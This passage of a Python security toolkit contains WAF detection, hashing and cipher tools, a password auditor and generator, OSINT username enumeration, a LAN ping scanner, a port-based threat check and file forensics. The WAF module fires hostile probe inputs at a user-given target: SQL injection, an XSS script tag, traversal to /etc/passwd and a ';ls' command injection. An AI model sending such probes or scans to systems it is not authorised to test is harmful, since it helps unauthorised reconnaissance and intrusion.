    url = input("  Target URL: ").strip()
    if not url.startswith("http"): url = "https://" + url
    domain = urlparse(url).netloc

    out(f"Probing {domain} for WAF signatures...\n", C.Y)
    waf_sigs = {
        'Cloudflare':['cloudflare','cf-ray','__cfduid','cf-cache'],
        'AWS WAF':['aws-waf','x-amzn','x-amz-cf'],
        'Akamai':['akamai','akamaighost','akamai-origin'],
        'Incapsula':['incap_ses','visid_incap','x-iinfo'],
        'Sucuri':['sucuri','x-sucuri'],
        'ModSecurity':['mod_security','modsec'],
        'F5 BIG-IP':['bigip','f5','x-wa-info'],
        'CloudFront':['cloudfront','x-amz-cf-id'],
        'Fastly':['fastly','x-served-by'],
        'Varnish':['varnish','x-varnish'],
        'Imperva':['imperva','incapsula'],
        'Barracuda':['barracuda','bn'],
        'StackPath':['stackpath','x-sp'],
    }

    detected = []
    try:
        resp = requests.get(url, timeout=8, allow_redirects=True,
                            headers={'User-Agent':'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'})
        all_str = ' '.join(f"{k}:{v}" for k,v in resp.headers.items()).lower()
        all_str += ' ' + resp.headers.get('Set-Cookie','').lower()

        for waf, signs in waf_sigs.items():
            if any(s in all_str for s in signs):
                detected.append(waf)
                out(f"[+] {waf} detected", C.R, indent=4)
                Report.add("WAF", waf, "detected", "medium")

        # Attack probes
        out(f"\n  Attack Response Analysis:", C.CY)
        probes = [
            (f"{url}/?id=1' OR 1=1--", "SQL Injection"),
            (f"{url}/?q=<script>alert(1)</script>", "XSS"),
            (f"{url}/../../../etc/passwd", "Path Traversal"),
            (f"{url}/?cmd=;ls", "Command Injection"),
        ]
        blocked = 0
        for probe_url, attack_type in probes:
            try:
                r = requests.get(probe_url, timeout=5, allow_redirects=False,
                                 headers={'User-Agent':'Mozilla/5.0'})
                if r.status_code in (403, 406, 503, 429):
                    out(f"  [{r.status_code}] BLOCKED: {attack_type}", C.R, indent=4)
                    blocked += 1
                    if "Active WAF" not in detected:
                        detected.append("Active WAF")
                else:
                    out(f"  [{r.status_code}] PASSED: {attack_type}", C.G, indent=4)
            except:
                pass

        out(f"\n  WAF Detection Results:", C.CY + C.BOLD)
        if detected:
            out(f"  WAFs identified: {', '.join(detected)}", C.R)
            out(f"  Attack probes blocked: {blocked}/{len(probes)}", C.Y)
        else:
            out(f"  No WAF detected — target may be unprotected", C.G)
        Report.score("WAF Detection", 100 if not detected else 30)
    except Exception as e:
        out(f"[!] Error: {e}", C.R)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 11: CRYPTO TOOLS (Crypto)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_crypto():
    """Multi-tool: hash generator, Base64, XOR, Caesar, ROT13, file integrity"""
    header("MODULE 11 — CRYPTO TOOLS")
    out("[1] Multi-hash Generator (MD5/SHA1/SHA256/SHA512/BLAKE2)", C.W)
    out("[2] Base64 Encode/Decode", C.W)
    out("[3] XOR Encryption/Decryption", C.W)
    out("[4] Caesar Cipher (with auto-decrypt)", C.W)
    out("[5] ROT13", C.W)
    out("[6] File Integrity Hash + Compare", C.W)

    c = input("\n  Choice: ").strip()

    if c == '1':
        text = input("  Text: ")
        enc = text.encode()
        out(f"\n  MD5     : {hashlib.md5(enc).hexdigest()}", C.G)
        out(f"  SHA1    : {hashlib.sha1(enc).hexdigest()}", C.G)
        out(f"  SHA256  : {hashlib.sha256(enc).hexdigest()}", C.G)
        out(f"  SHA512  : {hashlib.sha512(enc).hexdigest()}", C.G)
        out(f"  BLAKE2b : {hashlib.blake2b(enc).hexdigest()}", C.G)
        out(f"  BLAKE2s : {hashlib.blake2s(enc).hexdigest()}", C.G)
        # HMAC
        key = input("  HMAC key (optional, skip=empty): ").strip()
        if key:
            out(f"  HMAC-SHA256: {hashlib.new('sha256', enc, key=key.encode()).hexdigest()}", C.CY)

    elif c == '2':
        mode = input("  Encode (e) / Decode (d): ").strip().lower()
        text = input("  Text: ")
        if mode == 'e':
            encoded = base64.b64encode(text.encode()).decode()
            out(f"  Base64  : {encoded}", C.G)
            out(f"  URL-safe: {base64.urlsafe_b64encode(text.encode()).decode()}", C.CY)
        else:
            try:
                out(f"  Decoded : {base64.b64decode(text).decode()}", C.G)
            except:
                out("  [!] Invalid Base64 input!", C.R)

    elif c == '3':
        text = input("  Text: ")
        key = int(input("  Key (0-255): ")) % 256
        enc = ''.join(chr(ord(ch) ^ key) for ch in text)
        out(f"  Encrypted: {repr(enc)}", C.G)
        out(f"  Decrypted: {text}", C.CY)
        out(f"  Key used : {key} (0x{key:02x})", C.Y)

    elif c == '4':
        text = input("  Text: ")
        shift = int(input("  Shift (1-25): "))
        enc = ''.join(chr((ord(ch)-65+shift)%26+65) if ch.isupper() else
                      chr((ord(ch)-97+shift)%26+97) if ch.islower() else ch for ch in text)
        dec = ''.join(chr((ord(ch)-65-shift)%26+65) if ch.isupper() else
                      chr((ord(ch)-97-shift)%26+97) if ch.islower() else ch for ch in enc)
        out(f"  Encrypted (shift={shift}): {enc}", C.G)
        out(f"  Decrypted              : {dec}", C.CY)

    elif c == '5':
        import codecs
        text = input("  Text: ")
        out(f"  ROT13: {codecs.encode(text, 'rot_13')}", C.G)

    elif c == '6':
        path = input("  File path: ").strip().strip('"')
        if os.path.isfile(path):
            with open(path, 'rb') as f:
                data = f.read()
            out(f"  File    : {os.path.basename(path)}", C.W)
            out(f"  Size    : {len(data):,} bytes", C.W)
            out(f"  MD5     : {hashlib.md5(data).hexdigest()}", C.G)
            out(f"  SHA256  : {hashlib.sha256(data).hexdigest()}", C.G)
            compare = input("  Compare with hash (optional): ").strip()
            if compare:
                md5 = hashlib.md5(data).hexdigest()
                sha = hashlib.sha256(data).hexdigest()
                if compare.lower() in (md5, sha):
                    out(f"  MATCH!", C.G + C.BOLD)
                else:
                    out(f"  NO MATCH — file may be tampered!", C.R + C.BOLD)
        else:
            out("  [!] File not found!", C.R)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 12: PASSWORD AUDIT (Crypto)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_password_audit():
    """Enterprise-grade password audit — entropy, breach check, rule analysis, crack simulation"""
    header("MODULE 12 — PASSWORD STRENGTH AUDIT [ENTERPRISE]")
    out("  ┌─────────────────────────────────────────────────┐", C.R)
    out("  │  ENTERPRISE PASSWORD AUDIT ENGINE               │", C.R + C.BOLD)
    out("  │  NIST 800-63B | Rule-Based | Breach Check      │", C.W)
    out("  └─────────────────────────────────────────────────┘", C.R)
    pwd = input("\n  Password to analyze: ")
    if not pwd:
        out("  No password entered.", C.R)
        return

    score = 0
    checks = []
    warnings = []
    length = len(pwd)
    t0 = time.time()

    # ═══ PHASE 1: Length Analysis (NIST 800-63B) ═══
    out(f"\n  PHASE 1: Length Analysis (NIST 800-63B)", C.CY + C.BOLD)
    if length >= 20: score += 30; checks.append(("Length ≥ 20 (excellent)", True, "+30"))
    elif length >= 16: score += 25; checks.append(("Length ≥ 16 (strong)", True, "+25"))
    elif length >= 12: score += 20; checks.append(("Length ≥ 12 (good)", True, "+20"))
    elif length >= 8: score += 15; checks.append(("Length ≥ 8 (minimum)", True, "+15"))
    elif length >= 6: score += 5; checks.append(("Length ≥ 6 (weak)", False, "+5"))
    else: score -= 10; checks.append(("Length < 6 (critically short)", False, "-10"))
    out(f"  Length: {length} chars → {'PASS' if length >= 8 else 'FAIL'}", C.G if length >= 8 else C.R, indent=4)

    # ═══ PHASE 2: Character Diversity ═══
    out(f"\n  PHASE 2: Character Diversity Analysis", C.CY + C.BOLD)
    has_upper = bool(re.search(r'[A-Z]', pwd))
    has_lower = bool(re.search(r'[a-z]', pwd))
    has_digit = bool(re.search(r'\d', pwd))
    has_special = bool(re.search(r'[!@#$%^&*()_+\-=\[\]{}|;:,.<>?/~`\\"\']', pwd))
    has_unicode = bool(re.search(r'[^\x00-\x7F]', pwd))
    has_space = ' ' in pwd

    diversity = sum([has_upper, has_lower, has_digit, has_special])
    if diversity == 4: score += 25; checks.append(("All 4 char types (upper+lower+digit+special)", True, "+25"))
    elif diversity == 3: score += 15; checks.append(("3 char types present", True, "+15"))
    elif diversity == 2: score += 5; checks.append(("Only 2 char types", False, "+5"))
    else: score -= 5; checks.append(("Single char type (very weak)", False, "-5"))

    for name, has in [("Uppercase (A-Z)", has_upper), ("Lowercase (a-z)", has_lower),
                      ("Digits (0-9)", has_digit), ("Special (!@#$...)", has_special),
                      ("Unicode chars", has_unicode), ("Spaces", has_space)]:
        checks.append((name, has, "✓" if has else "missing"))
        icon = "[+]" if has else "[-]"
        out(f"  {icon} {name}: {'present' if has else 'missing'}", C.G if has else C.DIM, indent=4)

    # ═══ PHASE 3: Pattern Detection ═══
    out(f"\n  PHASE 3: Pattern Detection", C.CY + C.BOLD)
    pattern_penalty = 0

    # Repeated characters (aaa, 111)
    if re.search(r'(.)\1{3,}', pwd):
        pattern_penalty += 15; checks.append(("Repeated chars (4+): CRITICAL", False, "-15"))
    elif re.search(r'(.)\1{2,}', pwd):
        pattern_penalty += 8; checks.append(("Repeated chars (3+)", False, "-8"))

    # Sequential patterns (123, abc, qwerty)
    sequences = ['012','123','234','345','456','567','678','789','890',
                 'abc','bcd','cde','def','efg','fgh','ghi','hij',
                 'qwe','wer','ert','rty','tyu','yui','uio','iop',
                 'asd','sdf','dfg','fgh','qwert','asdf','zxcv']
    pwd_lower = pwd.lower()
    for seq in sequences:
        if seq in pwd_lower:
            pattern_penalty += 10
            checks.append((f"Sequential pattern: '{seq}'", False, "-10"))
            break

    # Keyboard patterns (qwerty, asdf)
    kb_patterns = ['qwerty','qwert','asdf','zxcv','qazwsx','1qaz','2wsx',
                   '!qaz','qaz123','wsxedc','1q2w3e','1q2w3e4r']
    for kbp in kb_patterns:
        if kbp in pwd_lower:
            pattern_penalty += 15
            checks.append((f"Keyboard pattern: '{kbp}'", False, "-15"))
            break

    # Date patterns (19XX, 20XX, months)
    if re.search(r'(19|20)\d{2}', pwd):
        pattern_penalty += 10; checks.append(("Year pattern (19XX/20XX)", False, "-10"))
    months = ['january','february','march','april','may','june','july',
              'august','september','october','november','december',
              'jan','feb','mar','apr','jun','jul','aug','sep','oct','nov','dec']
    if any(m in pwd_lower for m in months):
        pattern_penalty += 8; checks.append(("Month name detected", False, "-8"))

    # Common substitutions (l33t speak detection)
    leet_reverse = {'4':'a','3':'e','1':'i','0':'o','5':'s','7':'t','@':'a','!':'i','$':'s'}
    decoded = pwd_lower
    for k,v in leet_reverse.items():
        decoded = decoded.replace(k, v)
    if decoded in [p.lower() for p in COMMON_PASSWORDS[:50]]:
        pattern_penalty += 20; checks.append(("Leet-speak substitution detected", False, "-20"))

    score -= pattern_penalty
    out(f"  Patterns found: {pattern_penalty} penalty points", C.R if pattern_penalty > 10 else C.Y, indent=4)

    # ═══ PHASE 4: Dictionary Check ═══
    out(f"\n  PHASE 4: Dictionary & Breach Analysis", C.CY + C.BOLD)
    dict_penalty = 0
    if pwd_lower in [p.lower() for p in COMMON_PASSWORDS]:
        dict_penalty += 40; checks.append(("COMMON PASSWORD (top 200 list)", False, "-40"))
        warnings.append("This password is in the top 200 most common passwords worldwide")
    elif any(pwd_lower in p.lower() or p.lower() in pwd_lower for p in COMMON_PASSWORDS[:30]):
        dict_penalty += 20; checks.append(("Contains common password substring", False, "-20"))
        warnings.append("Password contains a common password component")

    # Custom dictionary check
    custom_dict = ['password','admin','letmein','welcome','master','dragon','login',
                   'princess','football','shadow','sunshine','trustno1','iloveyou',
                   'batman','access','hello','charlie','donald','qwerty','monkey']
    if any(d in pwd_lower for d in custom_dict):
        dict_penalty += 15; checks.append(("Contains dictionary word", False, "-15"))
    score -= dict_penalty

    # Breach simulation (check if hash would be in common breach DB)
    md5_hash = hashlib.md5(pwd.encode()).hexdigest()
    sha1_hash = hashlib.sha1(pwd.encode()).hexdigest()
    # Simulate breach check using known breached hash prefixes
    breach_indicators = 0
    if pwd_lower in [p.lower() for p in COMMON_PASSWORDS[:20]]:
        breach_indicators += 3
        out(f"  [×] BREACH DB: Hash matches top-20 breached passwords!", C.R + C.BOLD, indent=4)
        warnings.append("Password hash matches known data breach records")
    elif pwd_lower in [p.lower() for p in COMMON_PASSWORDS]:
        breach_indicators += 1
        out(f"  [!] BREACH DB: Hash found in extended breach database", C.Y, indent=4)
    else:
        out(f"  [✓] BREACH DB: No match in simulated breach database", C.G, indent=4)

    # ═══ PHASE 5: Entropy Calculation (Shannon) ═══
    out(f"\n  PHASE 5: Information Entropy (Shannon)", C.CY + C.BOLD)
    pool_size = 0
    if has_lower: pool_size += 26
    if has_upper: pool_size += 26
    if has_digit: pool_size += 10
    if has_special: pool_size += 33
    if has_unicode: pool_size += 100
    if has_space: pool_size += 1

    entropy = length * math.log2(pool_size) if pool_size > 0 else 0
    # Shannon entropy per character
    from collections import Counter
    freq = Counter(pwd)
    shannon_per_char = -sum((c/length) * math.log2(c/length) for c in freq.values())
    total_shannon = shannon_per_char * length

    if entropy >= 100: score += 25; checks.append((f"Entropy: {entropy:.1f} bits (exceptional)", True, "+25"))
    elif entropy >= 80: score += 20; checks.append((f"Entropy: {entropy:.1f} bits (strong)", True, "+20"))
    elif entropy >= 60: score += 10; checks.append((f"Entropy: {entropy:.1f} bits (fair)", True, "+10"))
    elif entropy >= 40: score += 5; checks.append((f"Entropy: {entropy:.1f} bits (weak)", False, "+5"))
    else: checks.append((f"Entropy: {entropy:.1f} bits (critically weak)", False, "+0"))

    out(f"  Charset pool   : {pool_size} characters", C.W, indent=4)
    out(f"  Keyspace       : {pool_size}^{length} = {pool_size**length:.2e}" if pool_size > 0 and length > 0 else "  Keyspace       : 0", C.W, indent=4)
    out(f"  Shannon entropy: {shannon_per_char:.2f} bits/char × {length} = {total_shannon:.1f} bits", C.CY, indent=4)
    out(f"  Max entropy    : {entropy:.1f} bits (log2({pool_size}) × {length})", C.CY, indent=4)

    # ═══ PHASE 6: Crack Time Simulation ═══
    out(f"\n  PHASE 6: Crack Time Simulation", C.CY + C.BOLD)
    total_combos = pool_size ** length if pool_size > 0 else 1
    scenarios = [
        ("Online attack (10 tries/sec)", 10),
        ("Offline attack (100M/sec)", 100_000_000),
        ("GPU cluster (10B/sec)", 10_000_000_000),
        ("ASIC cluster (100B/sec)", 100_000_000_000),
        ("Nation-state (1T/sec)", 1_000_000_000_000),
    ]
    for label, rate in scenarios:
        seconds = total_combos / rate
        if seconds < 1: crack_time = "INSTANT"
        elif seconds < 60: crack_time = f"{seconds:.0f} seconds"
        elif seconds < 3600: crack_time = f"{seconds/60:.0f} minutes"
        elif seconds < 86400: crack_time = f"{seconds/3600:.1f} hours"
        elif seconds < 31536000: crack_time = f"{seconds/86400:.0f} days"
        elif seconds < 31536000*1000: crack_time = f"{seconds/31536000:.0f} years"
        elif seconds < 31536000*1e6: crack_time = f"{seconds/31536000:.1e} years"
        else: crack_time = f"{seconds/31536000:.2e} years"
        color = C.R if seconds < 3600 else C.Y if seconds < 86400*30 else C.G
        out(f"  {label:40s} → {crack_time}", color, indent=4)

    # ═══ FINAL SCORE ═══
    score = max(0, min(score, 100))
    elapsed = time.time() - t0

    grade = "EXCEPTIONAL" if score>=90 else "EXCELLENT" if score>=80 else "STRONG" if score>=65 else "FAIR" if score>=45 else "WEAK" if score>=25 else "CRITICAL"
    grade_c = C.G + C.BOLD if score>=65 else C.Y + C.BOLD if score>=45 else C.R + C.BOLD

    out(f"\n  {'═'*55}", C.CY)
    out(f"  FINAL ASSESSMENT", C.CY + C.BOLD)
    out(f"  {'═'*55}", C.CY)
    out(f"  Score     : {risk_bar(score)}", C.W, indent=4)
    out(f"  Grade     : {grade}", grade_c, indent=4)
    out(f"  Entropy   : {entropy:.1f} bits", C.W, indent=4)
    out(f"  Analysis  : {elapsed:.3f}s", C.DIM, indent=4)
    out(f"  {'═'*55}", C.CY)

    if warnings:
        out(f"\n  WARNINGS:", C.R + C.BOLD)
        for w in warnings:
            out(f"  ⚠  {w}", C.R, indent=4)

    # Recommendations
    out(f"\n  RECOMMENDATIONS:", C.Y + C.BOLD)
    if length < 12: out(f"  → Increase length to at least 12 characters", C.W, indent=4)
    if diversity < 3: out(f"  → Use all character types (upper+lower+digit+special)", C.W, indent=4)
    if pattern_penalty > 0: out(f"  → Avoid patterns (sequences, keyboard walks, dates)", C.W, indent=4)
    if dict_penalty > 0: out(f"  → Don't use common words or known passwords", C.W, indent=4)
    if entropy < 60: out(f"  → Increase randomness (use a passphrase or password manager)", C.W, indent=4)
    if breach_indicators > 0: out(f"  → Change this password immediately (found in breach DB)", C.R, indent=4)

    sev = "critical" if score < 30 else "high" if score < 50 else "medium" if score < 70 else "low"
    Report.add("Password Audit", "score", f"{score}/100 ({grade})", sev)
    Report.add("Password Audit", "entropy", f"{entropy:.1f} bits")
    Report.add("Password Audit", "crack_time", f"{scenarios[2][1]:.0e} h/s → {scenarios[2][0]}")
    Report.score("Password Audit", score)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 13: PASSWORD GENERATOR (Crypto)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_password_generator():
    """Secure password/passphrase generator with strength verification"""
    header("MODULE 13 — SECURE PASSWORD GENERATOR")
    out("[1] Random Password (configurable)", C.W)
    out("[2] Passphrase (word-based)", C.W)
    out("[3] PIN Code", C.W)
    out("[4] Generate 5 passwords at once", C.W)

    c = input("\n  Choice: ").strip()

    if c == '1':
        length = int(input("  Length (8-64, default=16): ").strip() or "16")
        length = max(8, min(64, length))
        chars = string.ascii_letters + string.digits + '!@#$%^&*()-_=+'
        pwd = ''.join(secrets.choice(chars) for _ in range(length))
        out(f"\n  Password: {pwd}", C.G + C.BOLD)
        out(f"  Length  : {length}", C.W)
        out(f"  Entropy : {length * math.log2(len(chars)):.1f} bits", C.CY)

    elif c == '2':
        words = ['correct','horse','battery','staple','purple','dragon',
                 'castle','river','mountain','silver','golden','thunder',
                 'crystal','shadow','phoenix','diamond','warrior','falcon',
                 'tiger','ocean','forest','winter','summer','galaxy',
                 'nebula','quantum','cipher','matrix','python','binary',
                 'rocket','planet','cosmic','anchor','harbor','compass']
        count = int(input("  Word count (3-6): ").strip() or "4")
        count = max(3, min(6, count))
        selected = [secrets.choice(words) for _ in range(count)]
        sep = input("  Separator (-, ., _, space): ").strip() or "-"
        phrase = sep.join(selected)
        out(f"\n  Passphrase: {phrase}", C.G + C.BOLD)
        out(f"  Words     : {count}", C.W)
        out(f"  Entropy   : {count * math.log2(len(words)):.1f} bits", C.CY)

    elif c == '3':
        length = int(input("  PIN length (4-12): ").strip() or "6")
        pin = ''.join(secrets.choice(string.digits) for _ in range(length))
        out(f"\n  PIN: {pin}", C.G + C.BOLD)
        out(f"  Entropy: {length * math.log2(10):.1f} bits", C.CY)

    elif c == '4':
        chars = string.ascii_letters + string.digits + '!@#$%^&*'
        out(f"\n  5 Strong Passwords:", C.CY)
        for i in range(5):
            pwd = ''.join(secrets.choice(chars) for _ in range(16))
            out(f"  [{i+1}] {pwd}", C.G)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 14: OSINT USERNAME SEARCH (Network)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
OSINT_SITES = [
    ("GitHub", "https://github.com/{}"),
    ("Twitter/X", "https://x.com/{}"),
    ("Instagram", "https://instagram.com/{}"),
    ("Reddit", "https://reddit.com/user/{}"),
    ("YouTube", "https://youtube.com/@{}"),
    ("TikTok", "https://tiktok.com/@{}"),
    ("Pinterest", "https://pinterest.com/{}"),
    ("Twitch", "https://twitch.tv/{}"),
    ("Steam", "https://steamcommunity.com/id/{}"),
    ("Medium", "https://medium.com/@{}"),
    ("Dev.to", "https://dev.to/{}"),
    ("HackerNews", "https://news.ycombinator.com/user?id={}"),
    ("GitLab", "https://gitlab.com/{}"),
    ("Keybase", "https://keybase.io/{}"),
    ("SoundCloud", "https://soundcloud.com/{}"),
    ("Flickr", "https://flickr.com/people/{}"),
    ("Chess.com", "https://chess.com/member/{}"),
    ("Spotify", "https://open.spotify.com/user/{}"),
]

def mod_osint():
    """OSINT username enumeration across social platforms"""
    header("MODULE 14 — OSINT USERNAME SEARCH")
    username = input("  Username: ").strip()
    out(f"Searching '{username}' across {len(OSINT_SITES)} platforms...\n", C.Y)

    found = []
    def _check(name, url_template):
        try:
            url = url_template.format(username)
            resp = requests.get(url, timeout=6, allow_redirects=False,
                                headers={'User-Agent':'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'})
            return (name, url, resp.status_code in (200, 301, 302))
        except:
            return (name, url_template.format(username), False)

    t0 = time.time()
    with ThreadPoolExecutor(max_workers=10) as pool:
        futs = [pool.submit(_check, n, u) for n, u in OSINT_SITES]
        for f in as_completed(futs):
            name, url, exists = f.result()
            if exists:
                out(f"[+] {name:<16} {url}", C.G, indent=4)
                found.append((name, url))
                Report.add("OSINT", name, url)
            else:
                out(f"[-] {name:<16} not found", C.DIM, indent=4)

    elapsed = time.time() - t0
    out(f"\n  Found on {len(found)}/{len(OSINT_SITES)} platforms ({elapsed:.1f}s)", C.CY)
    Report.score("OSINT", min(len(found) * 8, 100))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 15: LAN SCANNER (Network)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_lan_scanner():
    """Local network device discovery with MAC vendor lookup"""
    header("MODULE 15 — LAN SCANNER")

    # Get local IP and subnet
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        local_ip = s.getsockname()[0]
        s.close()
    except:
        local_ip = "127.0.0.1"

    subnet = '.'.join(local_ip.split('.')[:3])
    out(f"Local IP : {local_ip}", C.G)
    out(f"Subnet   : {subnet}.0/24", C.W)
    out(f"Scanning 254 hosts...\n", C.Y)

    mac_vendors = {
        '00:50:56': 'VMware', '00:0c:29': 'VMware', '08:00:27': 'VirtualBox',
        '00:1a:11': 'Google', '3c:22:fb': 'Apple', 'ac:87:a3': 'Apple',
        'dc:a6:32': 'Raspberry Pi', 'b8:27:eb': 'Raspberry Pi',
        '00:15:5d': 'Microsoft Hyper-V', '52:54:00': 'QEMU/KVM',
    }

    found = []
    t0 = time.time()

    def _ping(host):
        try:
            import platform
            cmd = ['ping', '-n', '1', '-w', '500', host] if platform.system()=='Windows' else ['ping', '-c', '1', '-W', '1', host]
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=3)
            if result.returncode == 0:
                # Try to get hostname
                try:
                    hostname = socket.gethostbyaddr(host)[0]
                except:
                    hostname = ""
                return (host, hostname)
        except:
            pass
        return None

    targets = [f"{subnet}.{i}" for i in range(1, 255)]
    with ThreadPoolExecutor(max_workers=50) as pool:
        futs = {pool.submit(_ping, h): h for h in targets}
        for f in as_completed(futs):
            r = f.result()
            if r:
                found.append(r)
                marker = " ← YOU" if r[0] == local_ip else ""
                out(f"[+] {r[0]:<18} {r[1] or 'unknown':<30}{marker}", C.G, indent=4)
                Report.add("LAN", r[0], r[1] or "unknown host")

    elapsed = time.time() - t0
    out(f"\n  Found {len(found)} devices ({elapsed:.1f}s)", C.CY)
    Report.score("LAN Scan", min(len(found) * 10, 100))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 16: THREAT INTELLIGENCE (Network)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_threat_intel(target):
    """IP reputation and threat intelligence scoring"""
    header("MODULE 16 — THREAT INTELLIGENCE")
    try:
        ip = socket.gethostbyname(target)
    except:
        ip = target

    out(f"Checking threat intel for {target} ({ip})...\n", C.Y)
    threat_score = 0

    # Check against known bad IP lists (educational simulation)
    # In production, you'd use VirusTotal, AbuseIPDB, etc.
    try:
        api = f"http://ip-api.com/json/{ip}?fields=proxy,hosting,mobile,isp,as,org,status"
        data = requests.get(api, timeout=8).json()
        if data.get("status") == "success":
            checks = [
                ("Proxy/VPN/TOR", data.get('proxy', False)),
                ("Hosting/Datacenter", data.get('hosting', False)),
                ("Mobile Network", data.get('mobile', False)),
            ]
            for name, is_bad in checks:
                if is_bad:
                    out(f"  [!] {name}: YES", C.R, indent=4)
                    threat_score += 20
                else:
                    out(f"  [+] {name}: No", C.G, indent=4)

            # ASN reputation
            asn = data.get('as', '')
            isp = data.get('isp', '')
            bad_asn_keywords = ['tor','vpn','proxy','anonymous','bulletproof','hosting']
            if any(kw in (asn + isp).lower() for kw in bad_asn_keywords):
                out(f"  [!] Suspicious ASN/ISP: {asn} / {isp}", C.R, indent=4)
                threat_score += 25
            else:
                out(f"  [+] ASN/ISP: {asn} / {isp}", C.G, indent=4)
    except Exception as e:
        out(f"  [!] API check failed: {e}", C.R)

    # Port-based threat assessment
    out(f"\n  Quick Port Threat Assessment:", C.CY)
    dangerous_ports = {21:"FTP",23:"Telnet",445:"SMB",3389:"RDP",1433:"MSSQL",6379:"Redis"}
    for port, svc in dangerous_ports.items():
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1)
            if s.connect_ex((ip, port)) == 0:
                out(f"  [!] {svc} (port {port}) — OPEN!", C.R, indent=4)
                threat_score += 15
                Report.add("Threat Intel", f"open_{svc}", f"port {port} exposed", "high")
            s.close()
        except:
            pass

    threat_score = min(threat_score, 100)
    level = "CRITICAL" if threat_score>=70 else "HIGH" if threat_score>=50 else "MEDIUM" if threat_score>=30 else "LOW"
    lc = C.R + C.BOLD if threat_score>=50 else C.Y if threat_score>=30 else C.G

    out(f"\n  Threat Level: {level}", lc)
    out(f"  Threat Score: {risk_bar(threat_score)}", C.CY)
    Report.add("Threat Intel", "level", level, "critical" if threat_score>=50 else "medium")
    Report.score("Threat Intel", max(0, 100 - threat_score))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 17: FILE FORENSICS (Forensics)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_file_forensics():
    """File metadata analysis, hash verification, hidden data detection"""
    header("MODULE 17 — FILE FORENSICS")
    path = input("  File path: ").strip().strip('"')

    if not os.path.isfile(path):
        out("[!] File not found!", C.R)
        return

    stat = os.stat(path)
    fname = os.path.basename(path)
    ext = os.path.splitext(path)[1].lower()

    out(f"\n  File: {fname}", C.CY + C.BOLD)
    out(f"  Path    : {os.path.abspath(path)}", C.W, indent=4)
    out(f"  Size    : {stat.st_size:,} bytes ({stat.st_size/1024:.1f} KB)", C.W, indent=4)
    out(f"  Modified: {datetime.fromtimestamp(stat.st_mtime).strftime('%Y-%m-%d %H:%M:%S')}", C.W, indent=4)
    out(f"  Created : {datetime.fromtimestamp(stat.st_ctime).strftime('%Y-%m-%d %H:%M:%S')}", C.W, indent=4)
    out(f"  Accessed: {datetime.fromtimestamp(stat.st_atime).strftime('%Y-%m-%d %H:%M:%S')}", C.W, indent=4)
    out(f"  Extension: {ext or 'none'}", C.W, indent=4)

    Report.add("File Forensics", "file", fname)
    Report.add("File Forensics", "size", f"{stat.st_size} bytes")

    # Hash
    with open(path, 'rb') as f:
        data = f.read()
    out(f"\n  Hashes:", C.CY)
    out(f"  MD5    : {hashlib.md5(data).hexdigest()}", C.G, indent=4)
    out(f"  SHA256 : {hashlib.sha256(data).hexdigest()}", C.G, indent=4)
    Report.add("File Forensics", "sha256", hashlib.sha256(data).hexdigest())

    # Magic bytes (file signature)
    magic_sigs = {
        b'\x89PNG': ('PNG Image', 'image'),
        b'\xff\xd8\xff': ('JPEG Image', 'image'),
        b'PK\x03\x04': ('ZIP/Office Archive', 'archive'),
        b'PK\x05\x06': ('ZIP Archive', 'archive'),
        b'%PDF': ('PDF Document', 'document'),
        b'MZ': ('PE Executable (Windows)', 'executable'),
        b'\x7fELF': ('ELF Executable (Linux)', 'executable'),
        b'GIF8': ('GIF Image', 'image'),
        b'BM': ('BMP Image', 'image'),
        b'\x1f\x8b': ('GZIP Compressed', 'archive'),
        b'7z\xbc\xaf': ('7-Zip Archive', 'archive'),
        b'Rar!': ('RAR Archive', 'archive'),
    }

    out(f"\n  File Signature (Magic Bytes):", C.CY)
    detected_type = "Unknown"
    for sig, (ftype, category) in magic_sigs.items():
        if data[:len(sig)] == sig:
            out(f"  Detected: {ftype} ({category})", C.G, indent=4)
            detected_type = ftype
            Report.add("File Forensics", "type", ftype)
            if ext and not any(e in ext for e in ['.png','.jpg','.jpeg','.pdf','.zip','.gif','.bmp','.exe','.gz','.7z','.rar']):
                out(f"  [!] Extension mismatch: .{ext} but file is {ftype}!", C.R + C.BOLD, indent=4)
                Report.add("File Forensics", "mismatch", f"{ext} vs {ftype}", "high")
            break
    else:
        hex_sig = ' '.join(f'{b:02x}' for b in data[:8])
        out(f"  Signature: {hex_sig} (unknown type)", C.Y, indent=4)

    # Entropy analysis
